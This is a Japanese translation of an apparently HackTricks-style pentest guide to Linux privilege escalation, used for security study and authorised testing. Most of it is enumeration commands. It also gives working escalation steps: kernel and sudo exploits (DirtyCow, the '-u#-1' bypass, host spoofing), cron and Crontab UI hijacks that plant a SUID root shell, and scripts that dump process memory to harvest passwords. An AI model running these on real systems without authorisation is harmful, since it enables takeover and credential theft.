# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux権限昇格

{{#include ../../../banners/hacktricks-training.md}}

より広範な背景情報や、歴史的な列挙ワークフローについては、参考資料に記載されている g0tmi1k、Payatu、SANS、LPE Workshop、Linux-Privilege-Escalation、linux-private-i を参照してください。<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>システム情報

### <span class="translation-source-anchor" id="os-info"></span>OS情報

まず、稼働中のOSについて情報を集めましょう

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### パス

**`PATH` 変数内のいずれかのフォルダーに書き込み権限がある**場合、ライブラリやバイナリを乗っ取れる可能性があります。

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>環境情報

環境変数に興味深い情報、パスワード、APIキーが含まれていないか確認しましょう。

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>カーネルエクスプロイト

カーネルのバージョンを確認し、権限昇格に利用できるエクスプロイトがないか調べましょう。

[Kernel/LPE/CVE セクション](../../main-system-information/kernel-lpe-cves/README.md)には、ローカル権限昇格の事例と、Binary Exploitation にある Linux カーネルの詳細な解説へのリンクがまとめられています。事例を試す前に、影響を受けるビルドと設定を確認してください。

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

脆弱なカーネルの一覧と、すでに**コンパイル済みのエクスプロイト**をこちらで確認できます: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) と [exploitdb のエクスプロイト集](https://gitlab.com/exploit-database/exploitdb-bin-sploits)。<sup>[[12]](#references)</sup>\
**コンパイル済みのエクスプロイト**が見つかるその他のサイト: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

そのサイトから脆弱なカーネルのバージョンをすべて抽出するには、次のようにします。

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

カーネルエクスプロイトの検索に役立つツール:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)（被害ホスト上で実行。カーネル 2.x 向けのエクスプロイトのみを確認）

必ず**カーネルのバージョンを Google で検索**してください。使用中のカーネルバージョンがエクスプロイトの説明に記載されている場合があり、そのエクスプロイトが有効かどうかを確認できます。

その他のカーネルエクスプロイト手法:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2016-5195-dirtycow"></span>CVE-2016-5195（DirtyCow）

Linux 権限昇格 - Linux カーネル <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo のバージョン

次に示す、脆弱性のある sudo のバージョンに基づきます:

```bash
searchsploit sudo
```

この grep を使って、sudo のバージョンに脆弱性があるか確認できます。

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

上流版の sudo **1.9.14 から 1.9.17** では、sudo がユーザー管理下のディレクトリから `/etc/nsswitch.conf` を読み込む際に、権限のないローカルユーザーが `--chroot` オプションを使って root 権限に昇格できます。上流ではこれを **1.9.17p1** で修正しました。`sudo -V` が報告するのは `PATH` で選択されたバイナリだけなので、該当するパスにある root 所有で setuid が設定された実行可能な sudo バイナリをすべて確認してください。ディストリビューションのパッケージでは、上流のバージョン文字列を変えずに修正をバックポートしている場合があるため、ベンダーのパッケージ状況も確認してください。[sudo メンテナーの勧告](https://www.openwall.com/lists/oss-security/2025/06/30/3)を参照してください。<sup>[[28]](#references)[[29]](#references)</sup>

この[脆弱性](https://nvd.nist.gov/vuln/detail/CVE-2025-32463)を悪用するための[PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot)を紹介します。エクスプロイトを実行する前に、お使いの `sudo` のバージョンに脆弱性があり、`chroot` 機能がサポートされていることを確認してください。  

詳細については、元の[脆弱性に関する勧告](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)を参照してください。<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>sudo のホストベースルールの回避（CVE-2025-32462）

上流版の sudo **1.8.8 から 1.9.17** では、ホストベースの sudoers ルールを評価する際に、`sudo -h <host>` の**ユーザー指定のホスト名**が**実際のホスト名**の代わりに使われる可能性があります。上流ではこれを **1.9.17p1** で修正しました。ただし、選択されたホスト上に、ユーザーに適用される sudoers エントリが存在する必要があります。ローカルのポリシーに加えて、ベンダーによるバックポートと別の sudo バイナリも確認してください。[sudo メンテナーの勧告](https://www.openwall.com/lists/oss-security/2025/06/30/2)を参照してください。<sup>[[29]](#references)</sup>

Requirements:
- 脆弱性のある sudo のバージョン
- ホスト固有の sudoers ルール（ホストが現在のホスト名でも `ALL` でもない場合）

sudoers のパターン例：

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

許可されたホストを偽装して悪用する：

```bash
sudo -h devbox id
sudo -h devbox -i
```

選択した名前の名前解決が停止する場合は、そのホストでその名前がどのように解決されるかを確認してください。ログや設定ファイルに名前が記載されているだけでは、その名前が解決可能とは限りません。また、通常 `/etc/hosts` の変更には、特権を持つユーザーによる書き込みが必要です。

#### sudo < v1.8.28

この[上流版の Runas UID 回避](https://ubuntu.com/security/CVE-2019-14287)には、root を除外しながら、`ALL` ユーザーとしてコマンドを実行できる有効な sudo ルールが必要です。例：`(ALL, !root) /bin/bash`。さらに、認証要件を含め、そのルールを呼び出す権限がユーザーに必要です。インストール済みパッケージに関する勧告を確認してください。表示される上流バージョンが 1.8.28 未満のリリースにも、ベンダーが修正をバックポートしている場合があります。`!root` ルールがあることや、バージョンが古いことだけでは、脆弱性があるとは確認できません。受動的な列挙中に、特権コマンドをテストしないでください。

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesgの署名検証に失敗しました

HTBの**smasher2ボックス**で、この脆弱性が悪用される仕組みの**例**を確認してください

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>その他のシステム列挙

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>利用可能な防御機能を列挙する

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>コンテナからの脱出

コンテナ内にいる場合は、まず以下のコンテナセキュリティのセクションを確認し、その後、ランタイム固有の悪用方法のページに進んでください。


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>ドライブ

**何がマウントされ、何がアンマウントされているか**、またその場所と理由を確認してください。アンマウントされているものがあれば、マウントして機密情報がないか確認してみましょう

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>便利なソフトウェア

便利なバイナリを列挙する

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

また、**コンパイラがインストールされているか**確認してください。カーネルエクスプロイトを使う必要がある場合に役立ちます。使用するマシン上（またはそれに似た環境）でコンパイルすることが推奨されるためです

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>脆弱なソフトウェアのインストール状況

**インストール済みパッケージとサービスのバージョン**を確認してください。たとえば、権限昇格に悪用できる古いバージョンのNagiosが存在するかもしれません…\
疑わしいソフトウェアについては、バージョンを手動で確認することをおすすめします。

```bash
dpkg -l #Debian
rpm -qa #Centos
```

マシンにSSHでアクセスできる場合は、**OpenVAS**を使って、マシン内にインストールされている古く脆弱なソフトウェアを調べることもできます。

> [!NOTE] > _これらのコマンドでは、ほとんど役に立たない大量の情報が表示されます。そのため、インストール済みソフトウェアのバージョンに既知のエクスプロイトに対する脆弱性があるか確認できるOpenVASなどのアプリケーションを使うことをおすすめします_

## <span class="translation-source-anchor" id="processes"></span>プロセス

**どのプロセス**が実行されているか確認し、**本来より高い権限**で実行されているプロセスがないか調べてください（たとえば、Tomcatがrootで実行されていないか）。

```bash
ps aux
ps -ef
top -n 1
```

権限昇格に悪用できる可能性があるため、実行中の[**electron/cef/chromiumデバッガー**がないか](../../software-information/electron-cef-chromium-debugger-abuse.md)必ず確認してください。**Linpeas**は、プロセスのコマンドラインにある`--inspect`パラメーターを確認して、これらを検出します。\
また、**プロセスのバイナリに対する権限**も確認してください。誰かのファイルを上書きできるかもしれません。

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>ユーザーをまたぐ親子プロセスの連鎖

親プロセスとは**別のユーザー**で実行される子プロセスが、必ずしも悪意あるものとは限りませんが、**トリアージの手掛かり**として役立ちます。一部の切り替わりは想定内です（`root`がサービスユーザーのプロセスを起動する、ログインマネージャーがセッションプロセスを作成するなど）が、不自然な連鎖からはラッパー、デバッグ用ヘルパー、永続化、または実行時の信頼境界の弱さが見つかることがあります。

簡単な確認事項：

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

不審な連鎖を見つけたら、親プロセスのコマンドラインと、その動作に影響するすべてのファイル（`config`、`EnvironmentFile`、ヘルパースクリプト、作業ディレクトリ、書き込み可能な引数）を調べてください。実際の権限昇格の経路では、子プロセス自体は書き込み不可でも、**親プロセスが制御する設定ファイル**やヘルパーの連鎖に問題があるケースがいくつもありました。

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>削除済みの実行ファイルと、削除済みファイルを開いたままのプロセス

実行時の痕跡は、**削除後も**アクセスできることがよくあります。これは権限昇格だけでなく、機密ファイルをすでに開いているプロセスから証拠を復元する際にも役立ちます。

削除済みの実行ファイルを確認する：

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

`/proc/<PID>/exe`が`(deleted)`を指している場合、そのプロセスはメモリ上に残る古いバイナリイメージを実行中です。次の理由から、詳しく調べるべき強い兆候です。

- 削除された実行ファイルに、興味深い文字列や認証情報が含まれている可能性がある
- 実行中のプロセスが、役立つファイルディスクリプターを引き続き公開している可能性がある
- 削除済みの特権バイナリは、最近の改ざんや証拠隠滅の試みを示している可能性がある

削除済みで開かれたままのファイルをシステム全体から収集する：

```bash
lsof +L1
```

興味深いファイルディスクリプターが見つかったら、直接復元します。

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

これは、削除済みの秘密情報、スクリプト、データベースのエクスポート、またはフラグファイルをプロセスが開いたままにしている場合に特に有効です。

### <span class="translation-source-anchor" id="process-monitoring"></span>プロセスの監視

[**pspy**](https://github.com/DominicBreuker/pspy)などのツールを使って、プロセスを監視できます。頻繁に実行される脆弱なプロセスや、特定の条件が満たされたときに実行されるプロセスを特定するのに非常に役立ちます。

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>sudoでのLinux ProcMon

[Linux版ProcMon](https://github.com/microsoft/ProcMon-for-Linux)は、選択したプロセスやシステムコールを追跡し、SQLiteのトレースを保存できます。`sudo -l`で、制限なくroot権限で実行できる`procmon`コマンドが許可されている場合、別のユーザーのプロセスの入力や出力を監視できないか検討してください。この権限は調査の手掛かりにすぎません。トレーサーの対応状況、実効ポリシー、適切なプロセスが動作しているかどうかも関係します。トレースファイルに秘密情報が含まれることがあるため、許可されたエクスポートを慎重に調べ、無関係なプロセスの情報収集は避けてください。

### <span class="translation-source-anchor" id="process-memory"></span>プロセスメモリ

サーバーのサービスの中には、**メモリ内に認証情報を平文で保存する**ものがあります。\
通常、他のユーザーに属するプロセスのメモリを読み取るには**root権限**が必要です。そのため、これはたいてい、すでにroot権限を持っていて、さらに認証情報を見つけたい場合に役立ちます。\
ただし、**一般ユーザーでも、自分が所有するプロセスのメモリは読み取れる**ことを覚えておいてください。

> [!WARNING]
> なお、現在ではほとんどのマシンで**デフォルトでptraceが許可されていません**。そのため、権限のないユーザーとして実行している他のプロセスをダンプすることはできません。
>
> ファイル _**/proc/sys/kernel/yama/ptrace_scope**_ でptraceのアクセス可否を制御します。
>
> - **kernel.yama.ptrace_scope = 0**：同じUIDであれば、すべてのプロセスをデバッグできます。ptraceの従来の動作方式です。
> - **kernel.yama.ptrace_scope = 1**：親プロセスのみがデバッグできます。
> - **kernel.yama.ptrace_scope = 2**：CAP_SYS_PTRACE機能が必要となるため、管理者のみがptraceを使用できます。
> - **kernel.yama.ptrace_scope = 3**：ptraceでトレースできるプロセスはありません。一度設定すると、ptraceを再び有効にするには再起動が必要です。

パスワード保管庫のロックを一時的に解除する同一UIDのプロセスは、独立した認証情報の境界となる場合があります。トレースが許可されている場合、実行中でダンプ可能なプロセスから、入力システムコールやメモリを通じて保管庫のパスワードが漏れる可能性があります。暗号化された保管庫ファイル自体は保護されたままです。`ptrace_scope=0`は前提条件の1つにすぎません。認証情報の一致、対象のダンプ可能性、その他のLinuxセキュリティモジュール、プロセスの存続期間も関係します。保管庫のエントリをUnixのrootログインに使えるかどうかは、別途、認証情報の再利用を確認する必要があります。通常の列挙では、ポリシーと候補となるプロセスまたは保管庫のパスを報告し、入力を取得したり秘密情報を出力したりしないでください。[カーネルのYamaドキュメント](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html)と[ptraceのアクセスチェック](https://man7.org/linux/man-pages/man2/ptrace.2.html)を参照してください。

#### GDB

たとえばFTPサービスのメモリにアクセスできる場合、ヒープを取得して、その中から認証情報を検索できます。

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDBスクリプト

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps と /proc/$pid/mem

特定のプロセスIDについて、**mapsは、そのプロセスの仮想アドレス空間内でメモリがどのようにマッピングされているか**を示します。また、**マッピングされた各領域の権限**も表示します。**mem**疑似ファイルは、**プロセスのメモリそのものを公開します**。**maps**ファイルから、**読み取り可能なメモリ領域**とそのオフセットがわかります。この情報を使って、**memファイル内の位置を指定し、読み取り可能な領域をすべてダンプして**ファイルに保存します。

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem`からアクセスできるのは、システムの仮想メモリではなく**物理**メモリです。カーネルの仮想アドレス空間には、/dev/kmem を使ってアクセスできます。\
通常、`/dev/mem` の読み取りが許可されているのは、**root** と **kmem** グループのみです。

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>Linux 版 ProcDump

ProcDump は、Windows 向け Sysinternals ツールスイートの定番ツール ProcDump を Linux 向けに再構築したものです。[https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)から入手できます。

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>ツール

プロセスのメモリをダンプするには、次の方法があります。

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump)（root）- \_root 権限を不要にするよう手動で変更すれば、自分が所有するプロセスをダンプできます
- [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf)のスクリプト A.5（root 権限が必要）

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>プロセスメモリからの認証情報の取得

#### <span class="translation-source-anchor" id="manual-example"></span>手動での例

authenticator プロセスが実行中であることを確認した場合：

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

プロセスをダンプし（プロセスメモリをダンプするさまざまな方法については前のセクションを参照）、メモリ内の認証情報を検索できます。

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

このツール [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) は、**メモリから平文の認証情報を盗み取り**、いくつかの**よく知られたファイル**からも取得します。正常に動作させるには root 権限が必要です。

| 機能                                           | プロセス名         |
| ------------------------------------------------- | -------------------- |
| GDM パスワード（Kali デスクトップ、Debian デスクトップ）       | gdm-password         |
| Gnome キーリング（Ubuntu デスクトップ、ArchLinux デスクトップ） | GNOMEキーリングデーモン |
| LightDM（Ubuntu デスクトップ）                          | lightdm              |
| VSFTPd（アクティブな FTP 接続）                   | vsftpd               |
| Apache2（アクティブなHTTP Basic認証セッション）         | apache2              |
| OpenSSH（アクティブなSSHセッション - sudoの使用状況）        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>検索用正規表現/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>スケジュール済みジョブ/Cronジョブ

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI（alseambusher）がroot権限で実行中 – Webベースのスケジューラーを悪用した権限昇格

Web版「Crontab UI」パネル（alseambusher/crontab-ui）がroot権限で実行され、ループバックにのみバインドされている場合でも、SSHのローカルポートフォワーディングでアクセスし、特権ジョブを作成して権限を昇格できます。<sup>[[1]](#references)[[4]](#references)</sup>

一般的な手順
- `ss -ntlp` / `curl -v localhost:8000`で、ループバック専用ポート（例：127.0.0.1:8000）とBasic認証のレルムを特定する
- 運用関連のファイルから認証情報を探す：
  - 以下を含むバックアップ/スクリプト：`zip -P <password>`
  - `Environment="BASIC_AUTH_USER=..."`、`Environment="BASIC_AUTH_PWD=..."`を公開しているsystemdユニット
- トンネルを作成してログインする：
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- 高い権限のジョブを作成し、すぐに実行する（SUIDシェルを作成）：
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- これを使用する：
```bash
/tmp/rootshell -p   # root shell
```

セキュリティ強化
- Crontab UIをroot権限で実行しない。専用ユーザーを使い、権限を最小限に制限する
- localhostにバインドし、さらにファイアウォール/VPNでアクセスを制限する。パスワードを使い回さない
- ユニットファイルにシークレットを埋め込まない。シークレットストアまたはrootのみが読み取れるEnvironmentFileを使用する
- オンデマンドのジョブ実行について、監査/ログ記録を有効にする

スケジュール済みジョブに脆弱性がないか確認してください。rootが実行するスクリプトを悪用できるかもしれません（ワイルドカードの脆弱性？rootが使用するファイルを変更できる？シンボリックリンクを使える？rootが使用するディレクトリに特定のファイルを作成できる？）。

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

`run-parts`が使われている場合、実際に実行される名前を確認してください：

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

これにより誤検知を防げます。書き込み可能な定期実行用ディレクトリが役立つのは、ペイロードのファイル名がローカルの`run-parts`のルールに一致する場合だけです。

### <span class="translation-source-anchor" id="cron-path"></span>Cronのパス

たとえば、_/etc/crontab_ 内でPATHを確認できます: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_ユーザー「user」が /home/user に対する書き込み権限を持っている点に注目してください_)

このcrontabでrootユーザーがパスを設定せずにコマンドやスクリプトを実行しようとした場合。たとえば: _\* \* \* \* root overwrite.sh_\
次の方法でrootシェルを取得できます:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>ワイルドカードを使ったスクリプトをCronで実行する（ワイルドカードインジェクション）

root権限で実行されるスクリプト内のコマンドに「**\***」が含まれている場合、これを悪用して予期しない動作（権限昇格など）を引き起こせる可能性があります。例:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**ワイルドカードの前にパスが付いている場合、** _**/some/path/\***_ **、脆弱ではありません（** _**./\***_ **の場合も同様です）。**

ワイルドカードを悪用するその他の方法については、次のページを参照してください:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>CronログパーサーにおけるBash算術展開インジェクション

Bashの算術演算では、信頼できないテキストが式として解釈されることがあります。影響を受けるBashのコンテキストでは、その式内の配列添字によってコマンド置換が評価されることがあります。特権で実行されるcron／パーサーが、攻撃者によって制御されたログテキストをそのような算術比較に渡すと、置換コマンドがパーサーの実行ユーザー権限で実行される可能性があります。<sup>[[22]](#references)</sup>これは正確なBash式とバージョンに依存します。展開された変数内の単独の`$(...)0`文字列だけでは、再評価が起きることを確実に示すものではありません。

入力は、ファイルのメタデータや、ユーザーが書き込み可能な場所から読み取られた別のフィールドに由来する場合もあります。たとえば、画像の`Producer`タグを読み取り、`[[ "$producer" -eq "expected" ]]`と比較する特権クリーンアップスクリプトは、変数が引用符で囲まれていても算術比較を行います。スケジュールされた処理の実行ユーザー、タグの供給元となり得るファイル、比較前に行われる変換、そして正確なBashの挙動を追跡してください。テキストラベルには文字列比較を使い、数値には算術演算の前に入力が10進数字のみであることを検証してください。[Bashの算術演算ルール](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html)を参照してください。

- 典型的な脆弱パターン:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- 配列添字の仕組みを安全なローカル環境で確認する方法（特権プロセスやファイル変更なし）:
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

実際にスケジュールされたスクリプトと、それが開く入力のリテラルパスを追跡してください。ログファイル自体に書き込みできなくても、スティッキービットのない親ディレクトリへの書き込みと検索が可能なユーザーは、そのディレクトリエントリを置き換えられる場合があります。`namei -l`を使うと、これらの権限を区別しやすくなります。別の書き込み可能なログパス、読み取り不能なスケジューラー、またはそのフィールドをBashの算術演算として評価しないパーサーでは、この攻撃経路が成立することの証明にはなりません。

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cronスクリプトの上書きとシンボリックリンク

**cronスクリプトを変更できる**場合、root権限で実行されるスクリプトを利用して、簡単にシェルを取得できます。

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

root権限で実行されるスクリプトが、あなたに**完全なアクセス権があるディレクトリ**を使っている場合、そのフォルダーを削除し、あなたが制御するスクリプトを置いた別の場所への**シンボリックリンクを作成する**と役立つかもしれません

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>シンボリックリンクの検証と、より安全なファイルの扱い

パスを指定してファイルを読み書きする特権付きスクリプトやバイナリを調べる際は、リンクがどのように扱われるかを確認してください。

- `stat()`はシンボリックリンクをたどり、リンク先のメタデータを返します。
- `lstat()`はリンク自体のメタデータを返します。
- `readlink -f`と`namei -l`を使うと、最終的なリンク先を解決し、パスの各構成要素の権限を確認できます。

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

防御担当者や開発者がシンボリックリンクを悪用する手口への対策として使える、より安全な方法には次のものがあります。

- `O_EXCL`と`O_CREAT`を併用すると、パスがすでに存在する場合は失敗します（攻撃者が事前に作成したリンクやファイルを防ぎます）。
- `openat()`：信頼できるディレクトリのファイル記述子を基準に操作します。
- `mkstemp()`：安全な権限で一時ファイルをアトミックに作成します。

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>書き込み可能なペイロードを持つ、独自署名付きcronバイナリ
rootのcronジョブが実行するバイナリそのものに書き込める一般ユーザーは、権限境界を越えられる可能性があります。ただし、独自の署名チェックにより、署名されていない置き換えを拒否できます。記録されている事例では、root所有のELFファイルのモードは`0760`で、グループメンバーは書き込み可能、root所有者は実行可能でした。確認できるプロセストレースには、ジョブがバイナリを実行する前に`objcopy`が`.text_sig`を抽出している様子が示されていました。検証スクリプトの全体は読み取れませんでした。<sup>[[2]](#references)</sup>

成功した置き換えファイルには、漏えいした秘密の署名鍵を使い、ELF署名ツールで署名が付けられていました。その[形式に関するドキュメント](https://github.com/NUAA-WatchDog/linux-elf-binary-signer)では、実行ファイルの`.text`から生成される署名セクションについて説明されています。`.text_sig`に証明書や一致する文字列を追加しただけで、詳細が不明な検証処理を通過できるとは示されていません。書き込み可能な署名付きバイナリが悪用可能だと結論づける前に、実際にスケジュールされているパス、実効的な書き込み権限、rootによる実行、および検証ポリシーを確認してください。`.text_sig`セクションがあること自体は、調査時の手掛かりにすぎません。

